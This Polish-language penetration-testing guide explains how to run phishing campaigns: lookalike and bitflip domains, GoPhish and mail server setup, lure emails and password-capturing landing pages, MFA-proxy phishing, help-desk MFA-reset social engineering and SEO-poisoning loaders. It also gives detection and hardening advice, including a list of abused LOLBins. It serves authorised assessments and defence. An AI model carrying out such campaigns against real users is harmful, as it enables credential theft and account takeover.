# <span class="translation-source-anchor" id="phishing-methodology"></span>Metodyka phishingu

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Metodyka

1. Rozpoznanie ofiary
   1. Wybierz **domenę ofiary**.
   2. Przeprowadź podstawowe rozpoznanie witryny, **wyszukując portale logowania** używane przez ofiarę, i **zdecyduj** , który z nich będziesz **podszywać się pod**.
   3. Wykorzystaj **OSINT** , aby **znaleźć adresy e-mail**.
2. Przygotuj środowisko
   1. **Kup domenę** , której użyjesz do przeprowadzenia oceny podatności na phishing
   2. **Skonfiguruj rekordy** związane z usługą poczty e-mail (SPF, DMARC, DKIM, rDNS)
   3. Skonfiguruj VPS z **gophish**
3. Przygotuj kampanię
   1. Przygotuj **szablon wiadomości e-mail**
   2. Przygotuj **stronę internetową** do kradzieży danych logowania
4. Uruchom kampanię!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Wygeneruj podobne nazwy domen lub kup domenę cieszącą się zaufaniem

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Techniki modyfikowania nazw domen

- **Słowo kluczowe**: nazwa domeny **zawiera** ważne **słowo kluczowe** z oryginalnej domeny (np. zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Subdomena z łącznikiem**: zamień **kropkę na łącznik** w subdomenie (np. www-zelster.com).
- **Nowa domena najwyższego poziomu**: ta sama domena z **nową domeną najwyższego poziomu** (np. zelster.org)
- **Homoglif**: **zastępuje** literę w nazwie domeny **podobnie wyglądającą literą** (np. zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Przestawienie:** **zamienia miejscami dwie litery** w nazwie domeny (np. zelsetr.com).
- **Utworzenie liczby pojedynczej/mnogiej**: dodaje lub usuwa „s” na końcu nazwy domeny (np. zeltsers.com).
- **Pominięcie**: **usuwa jedną** z liter w nazwie domeny (np. zelser.com).
- **Powtórzenie:** **powtarza jedną** z liter w nazwie domeny (np. zeltsser.com).
- **Podmiana**: Podobnie jak homoglify, ale mniej ukryta. Zastępuje jedną z liter w nazwie domeny, być może literą znajdującą się na klawiaturze blisko oryginalnej (np. zektser.com).
- **Podział domeny**: Wstawia **kropkę** wewnątrz nazwy domeny (np. ze.lster.com).
- **Wstawienie**: **Wstawia literę** do nazwy domeny (np. zerltser.com).
- **Brak kropki**: Dodaje TLD do nazwy domeny (np. zelstercom.com).

**Narzędzia automatyczne**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Witryny**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Odwracanie bitów

Istnieje **możliwość automatycznego odwrócenia niektórych przechowywanych lub przesyłanych bitów** wskutek różnych czynników, takich jak rozbłyski słoneczne, promieniowanie kosmiczne lub błędy sprzętowe.

Gdy tę koncepcję **zastosuje się do żądań DNS**, możliwe jest, że **domena otrzymana przez serwer DNS** będzie inna niż domena pierwotnie żądana.

Na przykład zmiana pojedynczego bitu w domenie „windows.com” może zmienić ją na „windnws.com”.

Atakujący mogą **wykorzystać to, rejestrując wiele domen powstałych w wyniku odwrócenia bitów** , podobnych do domeny ofiary. Ich celem jest przekierowanie legalnych użytkowników do własnej infrastruktury.

Więcej informacji: [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Kup zaufaną domenę

Możesz wyszukać na [https://www.expireddomains.net/](https://www.expireddomains.net) wygasłą domenę, której możesz użyć.\
Aby upewnić się, że wygasła domena, którą zamierzasz kupić, **ma już dobrą pozycję w SEO** , możesz sprawdzić, jak jest sklasyfikowana w:

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Odkrywanie adresów e-mail

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (w 100% bezpłatne)
- [https://phonebook.cz/](https://phonebook.cz) (w 100% bezpłatne)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Aby **odkryć więcej** prawidłowych adresów e-mail lub **zweryfikować te** , które już udało Ci się odkryć, możesz sprawdzić, czy da się przeprowadzić atak brute force na serwery SMTP ofiary. [Dowiedz się tutaj, jak weryfikować/odkrywać adresy e-mail](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
Ponadto pamiętaj, że jeśli użytkownicy korzystają z **jakiegoś portalu internetowego, aby uzyskać dostęp do poczty**, możesz sprawdzić, czy jest on podatny na **atak brute force na nazwy użytkowników**, a jeśli to możliwe, wykorzystać tę lukę.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Konfigurowanie GoPhish

### <span class="translation-source-anchor" id="installation"></span>Instalacja

Możesz pobrać go z [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Pobierz i rozpakuj go w katalogu `/opt/gophish`, a następnie uruchom `/opt/gophish/gophish`\
W danych wyjściowych pojawi się hasło użytkownika admin na porcie 3333. Otwórz więc ten port i użyj tych danych logowania, aby zmienić hasło administratora. Może być konieczne przekierowanie tego portu do komputera lokalnego:

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### <span class="translation-source-anchor" id="configuration"></span>Konfiguracja

**Konfiguracja certyfikatu TLS**

Przed tym krokiem należy **mieć już kupioną domenę** , której zamierzasz używać, i musi ona **wskazywać** na **adres IP VPS-a** , na którym konfigurujesz **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Konfiguracja poczty**

Rozpocznij instalację: `apt-get install postfix`

Następnie dodaj domenę do następujących plików:

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Zmień też te zmienne w pliku `/etc/postfix/main.cf`:

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Na koniec zmodyfikuj pliki **`/etc/hostname`** i **`/etc/mailname`** , wpisując nazwę swojej domeny, a następnie **uruchom ponownie VPS-a.**

Teraz utwórz **rekord DNS A** dla `mail.<domain>`, wskazujący na **adres IP** VPS-a, oraz rekord **DNS MX** wskazujący na `mail.<domain>`

Teraz sprawdźmy, czy można wysłać wiadomość e-mail:

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Konfiguracja Gophish**

Zatrzymaj działanie gophish i skonfigurujmy go.\
Zmień plik `/opt/gophish/config.json` zgodnie z poniższym przykładem (zwróć uwagę na użycie https):

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Konfiguracja usługi gophish**

Aby utworzyć usługę gophish, która będzie uruchamiana automatycznie i zarządzana jako usługa, możesz utworzyć plik `/etc/init.d/gophish` o następującej zawartości:

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Dokończ konfigurację usługi i sprawdź jej działanie, wykonując:

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Konfiguracja serwera pocztowego i domeny

### <span class="translation-source-anchor" id="wait--be-legit"></span>Poczekaj i działaj zgodnie z prawem

Im starsza domena, tym mniejsze prawdopodobieństwo, że zostanie uznana za spam. Dlatego przed oceną podatności na phishing należy odczekać jak najdłużej (co najmniej 1 tydzień). Co więcej, jeśli umieścisz na niej stronę z branży cieszącej się dobrą reputacją, reputacja domeny będzie lepsza.

Pamiętaj, że nawet jeśli musisz poczekać tydzień, możesz już teraz dokończyć konfigurację.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Konfiguracja rekordu odwrotnego DNS (rDNS)

Ustaw rekord rDNS (PTR), który będzie rozwiązywał adres IP VPS-a na nazwę domeny.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Rekord Sender Policy Framework (SPF)

Musisz **skonfigurować rekord SPF dla nowej domeny**. Jeśli nie wiesz, czym jest rekord SPF, [**przeczytaj tę stronę**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Możesz użyć [https://www.spfwizard.net/](https://www.spfwizard.net), aby wygenerować swoją politykę SPF (użyj adresu IP maszyny VPS).

![Formularz kreatora SPF do generowania rekordu SPF dla domeny phishingowej](<../../images/image (1037).png>)

Oto zawartość, którą należy umieścić w rekordzie TXT domeny:

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Rekord DMARC (Domain-based Message Authentication, Reporting & Conformance)

Musisz **skonfigurować rekord DMARC dla nowej domeny**. Jeśli nie wiesz, czym jest rekord DMARC, [**przeczytaj tę stronę**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Musisz utworzyć nowy rekord DNS TXT dla nazwy hosta `_dmarc.<domain>`, zawierający następującą treść:

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Poczta identyfikowana kluczami domenowymi (DKIM)

Musisz **skonfigurować DKIM dla nowej domeny**. Jeśli nie wiesz, czym jest rekord DKIM, [**przeczytaj tę stronę**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Ten samouczek bazuje na: [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Musisz połączyć obie wartości B64 generowane przez klucz DKIM:
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Sprawdź ocenę konfiguracji poczty e-mail

Możesz to zrobić za pomocą [https://www.mail-tester.com/](https://www.mail-tester.com)\
Wystarczy otworzyć stronę i wysłać wiadomość e-mail na podany tam adres:

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Możesz również **sprawdzić konfigurację poczty e-mail** , wysyłając wiadomość na adres `check-auth@verifier.port25.com` i **odczytując odpowiedź** (w tym celu musisz **otworzyć** port **25** i sprawdzić odpowiedź w pliku _/var/mail/root_ jeśli wysyłasz wiadomość jako root).\
Sprawdź, czy wszystkie testy zakończyły się pomyślnie:

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Możesz też wysłać **wiadomość na kontrolowane przez siebie konto Gmail** i sprawdzić **nagłówki wiadomości e-mail** w skrzynce odbiorczej Gmaila. W polu nagłówka `Authentication-Results` powinna być obecna wartość `dkim=pass`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Usuwanie z czarnej listy Spamhouse

Strona [www.mail-tester.com](https://www.mail-tester.com) może wskazać, czy Twoja domena jest blokowana przez Spamhouse. Możesz poprosić o usunięcie domeny/adresu IP pod adresem: ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Usuwanie z czarnej listy Microsoftu

​​Możesz poprosić o usunięcie domeny/adresu IP pod adresem [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Tworzenie i uruchamianie kampanii GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Profil wysyłkowy

- Ustaw **nazwę identyfikującą** profil nadawcy
- Zdecyduj, z którego konta będziesz wysyłać wiadomości phishingowe. Propozycje: _noreply, support, servicedesk, salesforce..._
- Możesz pozostawić pola nazwy użytkownika i hasła puste, ale pamiętaj, aby zaznaczyć opcję Ignore Certificate Errors

![Utwórz i uruchom kampanię GoPhish — profil wysyłania: Możesz pozostawić pola nazwy użytkownika i hasła puste, ale pamiętaj, aby zaznaczyć opcję Ignore Certificate Errors](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Zaleca się użycie funkcji „**Wyślij testowy e-mail**”, aby sprawdzić, czy wszystko działa.\
> Zalecałbym **wysyłanie testowych e-maili na adresy 10min mail** , aby uniknąć trafienia na czarną listę podczas testów.

### <span class="translation-source-anchor" id="email-template"></span>Szablon e-maila

- Ustaw **nazwę, która pozwoli zidentyfikować** szablon
- Następnie wpisz **temat** (niczego dziwnego, po prostu coś, czego można się spodziewać w zwykłym e-mailu)
- Upewnij się, że zaznaczono opcję „**Dodaj obraz śledzący**”
- Napisz **szablon e-maila** (możesz użyć zmiennych, jak w poniższym przykładzie):

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Pamiętaj, że **aby zwiększyć wiarygodność e-maila**, zaleca się użycie podpisu z wiadomości e-mail od klienta. Oto kilka propozycji:

- Wyślij e-mail na **nieistniejący adres** i sprawdź, czy odpowiedź zawiera podpis.
- Wyszukaj **publiczne adresy e-mail** , takie jak info@ex.com, press@ex.com lub public@ex.com, wyślij na nie wiadomość i poczekaj na odpowiedź.
- Spróbuj skontaktować się z **którymś ze znalezionych, prawidłowych adresów e-mail** i poczekaj na odpowiedź

![Profil wysyłania — szablon e-maila: Spróbuj skontaktować się z którymś ze znalezionych, prawidłowych adresów e-mail i poczekaj na odpowiedź](<../../images/image (80).png>)

> [!TIP]
> Szablon e-maila umożliwia również **dołączanie plików do wysyłki**. Jeśli chcesz także przechwytywać wyzwania NTLM za pomocą specjalnie spreparowanych plików lub dokumentów, [przeczytaj tę stronę](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Strona docelowa

- Wpisz **nazwę**
- **Wpisz kod HTML** strony internetowej. Pamiętaj, że możesz **zaimportować** strony internetowe.
- Zaznacz opcje **Przechwytuj przesłane dane** i **Przechwytuj hasła**
- Ustaw **przekierowanie**

![Szablon e-maila — strona docelowa: Zaznacz opcje Przechwytuj przesłane dane i Przechwytuj hasła](<../../images/image (826).png>)

> [!TIP]
> Zazwyczaj trzeba zmodyfikować kod HTML strony i przetestować ją lokalnie (na przykład z użyciem serwera Apache), **aż uzyskasz zadowalający efekt.** Następnie wklej ten kod HTML w polu.\
> Pamiętaj, że jeśli chcesz **użyć zasobów statycznych** w kodzie HTML (na przykład plików CSS i JS), możesz zapisać je w katalogu _**/opt/gophish/static/endpoint**_ a następnie uzyskać do nich dostęp pod adresem _**/static/\<filename>**_

> [!TIP]
> W przypadku przekierowania możesz **przekierować użytkowników na legalną stronę główną** ofiary lub na przykład na stronę _/static/migration.html_ , wyświetlić **animację ładowania (**[**https://loading.io/**](https://loading.io)**) przez 5 sekund, a następnie poinformować, że proces zakończył się powodzeniem**.

### <span class="translation-source-anchor" id="users--groups"></span>Użytkownicy i grupy

- Ustaw nazwę
- **Zaimportuj dane** (pamiętaj, że aby skorzystać z szablonu w tym przykładzie, potrzebujesz imienia, nazwiska i adresu e-mail każdego użytkownika)

![Strona docelowa — Użytkownicy i grupy: Zaimportuj dane (pamiętaj, że aby skorzystać z szablonu w tym przykładzie, potrzebujesz imienia, nazwiska i adresu e-mail każdego użytkownika)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Kampania

Na koniec utwórz kampanię, wybierając nazwę, szablon wiadomości e-mail, stronę docelową, adres URL, profil wysyłki i grupę. Pamiętaj, że adres URL będzie linkiem wysyłanym ofiarom.

Pamiętaj, że **profil wysyłki umożliwia wysłanie testowej wiadomości e-mail, aby sprawdzić, jak będzie wyglądać końcowa wiadomość phishingowa**:

![Użytkownicy i grupy — Kampania: Pamiętaj, że profil wysyłki umożliwia wysłanie testowej wiadomości e-mail, aby sprawdzić, jak będzie wyglądać końcowa wiadomość phishingowa](<../../images/image (192).png>)

Gdy wszystko będzie gotowe, po prostu uruchom kampanię!

## <span class="translation-source-anchor" id="website-cloning"></span>Klonowanie witryny

Jeśli z jakiegoś powodu chcesz sklonować witrynę, odwiedź następującą stronę:


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Przynęta z naprawą certyfikatu sterowana przez C2 na zaatakowanej witrynie

Wstrzyknięty kod JavaScript w legalnej witrynie może ograniczyć przynętę typu watering hole do użytkowników systemu Windows i docelowego hosta, a następnie sprawdzić punkt końcowy operatora przed podmianą strony. W zaobserwowanym przebiegu `GET /image-check?t=<datetime>` serwer wybierał odwiedzających na podstawie adresu IP i geolokalizacji: **odpowiedź HTTP 200 oznaczała wyświetlenie prawdziwej strony**, natomiast brak odpowiedzi powodował zastąpienie jej lokalizowanym, fałszywym ostrzeżeniem Chrome o certyfikacie. To podmiana strony po stronie klienta, a nie błąd TLS przeglądarki; przynętą jest ścieżka, w której C2 jest niedostępne, więc nieudane sprawdzenie nie pozostawia strony bez zmian.<sup>[[16]](#references)</sup>

Przycisk **Zainstaluj certyfikat** w ostrzeżeniu wysyłał żądanie `POST /report-url` z JSON-em zawierającym `window.location.href` i rozpoczynał pobieranie pliku MSI. Instalator nadal wymagał uruchomienia przez użytkownika. Po uruchomieniu backdoor wysyłał żądanie `/register-ip`; podczas kolejnych wizyt na tym hoście serwer mógł wtedy zwrócić odpowiedź, która wyświetlała normalną stronę. Te trzy żądania pozwalają odróżnić wybór odwiedzającego, kliknięcie i uruchomienie; samo pobranie nie dowodzi, że instalator został uruchomiony.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Dokumenty i pliki z backdoorem

W niektórych testach phishingowych (głównie dla zespołów Red Team) możesz chcieć również **wysyłać pliki zawierające jakiś rodzaj backdoora** (na przykład C2 albo coś, co wywoła uwierzytelnianie).\
Przykłady znajdziesz na następującej stronie:


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Wyłudzanie danych uwierzytelniających MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Przez proxy MitM

Poprzedni atak jest dość sprytny, ponieważ podszywasz się pod prawdziwą witrynę i zbierasz informacje wprowadzane przez użytkownika. Niestety, jeśli użytkownik nie podał poprawnego hasła lub jeśli podszywana aplikacja jest skonfigurowana do korzystania z uwierzytelniania dwuskładnikowego, **te informacje nie pozwolą ci podszyć się pod oszukanego użytkownika**.

W tym miejscu przydatne są narzędzia takie jak [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) i [**muraena**](https://github.com/muraenateam/muraena). To narzędzie pozwala przeprowadzić atak typu MitM. W uproszczeniu atak przebiega następująco:

1. Podszywasz się pod formularz **logowania** prawdziwej strony.
2. Użytkownik **wysyła** swoje **dane uwierzytelniające** na twoją fałszywą stronę, a narzędzie przesyła je do prawdziwej witryny, **sprawdzając, czy są poprawne**.
3. Jeśli konto jest skonfigurowane z **uwierzytelnianiem dwuskładnikowym**, strona MitM poprosi o jego kod, a gdy **użytkownik go wprowadzi** , narzędzie prześle go do prawdziwej witryny.
4. Po uwierzytelnieniu użytkownika ty, jako atakujący, będziesz mieć **przechwycone dane uwierzytelniające, kod uwierzytelniania dwuskładnikowego, plik cookie i wszelkie informacje** zebrane podczas interakcji w trakcie działania narzędzia w trybie MitM.

### <span class="translation-source-anchor" id="via-vnc"></span>Przez VNC

A co, zamiast **wysyłać ofiarę na złośliwą stronę** wyglądającą tak samo jak oryginalna, przekierować ją do **sesji VNC z przeglądarką połączoną z prawdziwą stroną internetową**? Będziesz móc obserwować jej działania, wykraść hasło, użyte MFA, pliki cookie...\
Możesz to zrobić za pomocą [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Wykrywanie wykrycia

Oczywiście jednym z najlepszych sposobów, by dowiedzieć się, czy cię namierzono, jest **wyszukanie swojej domeny na czarnych listach**. Jeśli się na nich pojawi, oznacza to, że twoja domena została uznana za podejrzaną.\
Prostym sposobem na sprawdzenie, czy domena znajduje się na którejś z czarnych list, jest skorzystanie z [https://malwareworld.com/](https://malwareworld.com)

Istnieją jednak inne sposoby, by sprawdzić, czy ofiara **aktywnie poszukuje podejrzanej aktywności phishingowej w sieci** , jak wyjaśniono w:


{{#ref}}
detecting-phising.md
{{#endref}}

Możesz **kupić domenę o bardzo podobnej nazwie** do domeny ofiary **i/lub wygenerować certyfikat** dla **subdomeny** domeny, którą kontrolujesz, **zawierającej** **słowo kluczowe** z domeny ofiary. Jeśli **ofiara** wykona z nimi jakąkolwiek **interakcję DNS lub HTTP** , dowiesz się, że **aktywnie wyszukuje** podejrzane domeny i musisz zachować szczególną ostrożność.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Oceń phishing

Użyj [**Phishious** ](https://github.com/Rices/Phishious), aby ocenić, czy Twój e-mail trafi do folderu spamu, zostanie zablokowany, czy też dotrze do odbiorcy.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Kompromitacja tożsamości wymagająca bezpośredniego kontaktu (reset MFA przez help desk)

Współczesne grupy intruzów coraz częściej całkowicie pomijają przynęty e-mailowe i **bezpośrednio atakują proces obsługi zgłoszeń / odzyskiwania tożsamości** , aby obejść MFA.  Atak w całości opiera się na wykorzystaniu dostępnych narzędzi: gdy tylko operator uzyska prawidłowe dane uwierzytelniające, przechodzi do kolejnych etapów, korzystając z wbudowanych narzędzi administracyjnych – nie potrzeba żadnego złośliwego oprogramowania.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Przebieg ataku
1. Rozpoznanie ofiary 
   * Zbieranie danych osobowych i służbowych z LinkedIn, wycieków danych, publicznych repozytoriów GitHub itp.  
   * Identyfikowanie tożsamości o dużej wartości (kadra kierownicza, dział IT, finanse) i ustalenie **dokładnej procedury help desku** resetowania hasła / MFA.
2. Inżynieria społeczna w czasie rzeczywistym  
   * Kontakt telefoniczny, przez Teams lub czat z help deskiem z podaniem się za cel ataku (często z użyciem **sfałszowanego identyfikatora dzwoniącego** lub **sklonowanego głosu**).  
   * Podanie wcześniej zebranych danych osobowych w celu przejścia weryfikacji opartej na wiedzy.  
   * Przekonanie pracownika do **zresetowania sekretu MFA** lub wykonania **podmiany karty SIM** dla zarejestrowanego numeru telefonu.
3. Natychmiastowe działania po uzyskaniu dostępu (w rzeczywistych przypadkach ≤60 min)  
   * Uzyskanie przyczółka za pośrednictwem dowolnego portalu logowania jednokrotnego (SSO).  
   * Wyliczanie informacji o AD / AzureAD za pomocą wbudowanych narzędzi (bez zrzucania plików binarnych):
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Ruch boczny z użyciem **WMI**, **PsExec** lub legalnych agentów **RMM** już dodanych do listy dozwolonych w środowisku.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Wykrywanie i ograniczanie skutków
* Odzyskiwanie tożsamości przez dział pomocy technicznej traktuj jako **operację uprzywilejowaną** — wymagaj uwierzytelniania podwyższonego poziomu i zgody przełożonego.
* Wdróż reguły **wykrywania zagrożeń dotyczących tożsamości i reagowania na nie (ITDR)** / **UEBA** , które będą generować alerty w przypadku:  
  * Zmiany metody MFA oraz uwierzytelnienia z nowego urządzenia / lokalizacji geograficznej.  
  * Natychmiastowego podwyższenia uprawnień tego samego podmiotu (użytkownik → administrator).  
* Nagrywaj rozmowy z działem pomocy technicznej i wymagaj **oddzwonienia na wcześniej zarejestrowany numer** przed zresetowaniem hasła.
* Wdróż mechanizm **Just-In-Time (JIT) / zarządzania dostępem uprzywilejowanym** , aby nowo zresetowane konta **nie** dziedziczyły automatycznie tokenów o wysokich uprawnieniach.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Oszustwa na dużą skalę – zatruwanie SEO i kampanie „ClickFix”
Grupy przestępcze rekompensują koszty precyzyjnych operacji masowymi atakami, które zamieniają **wyszukiwarki i sieci reklamowe w kanały dostarczania**.<sup>[[6]](#references)</sup>

1. **Zatruwanie SEO / złośliwe reklamy** promują fałszywy wynik, taki jak `chromium-update[.]site`, na szczycie reklam w wyszukiwarce.
2. Ofiara pobiera niewielki **program ładujący pierwszego etapu** (często JS/HTA/ISO). Przykłady zaobserwowane przez Unit 42:
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Program ładujący wykrada pliki cookie przeglądarki i bazy danych danych uwierzytelniających, a następnie pobiera **ukryty program ładujący** , który decyduje — *w czasie rzeczywistym* — czy wdrożyć:
   * RAT (np. AsyncRAT, RustDesk)
   * oprogramowanie ransomware / czyszczące dane
   * komponent zapewniający trwałość (klucz Run w rejestrze + zaplanowane zadanie)

### <span class="translation-source-anchor" id="hardening-tips"></span>Wskazówki dotyczące zabezpieczeń
* Blokuj nowo zarejestrowane domeny i wymuszaj **zaawansowane filtrowanie DNS / adresów URL** zarówno w *reklamach w wyszukiwarkach* , jak i w poczcie e-mail.
* Ogranicz instalowanie oprogramowania do podpisanych pakietów MSI / ze sklepu, a wykonywanie `HTA`, `ISO` i `VBS` blokuj za pomocą zasad.
* Monitoruj procesy potomne przeglądarek uruchamiające instalatory:
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Wyszukuj narzędzia LOLBins często nadużywane przez programy ładujące pierwszego etapu (np. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Przejmowanie kliknięć przycisku pobierania z przekierowaniem przez TDS
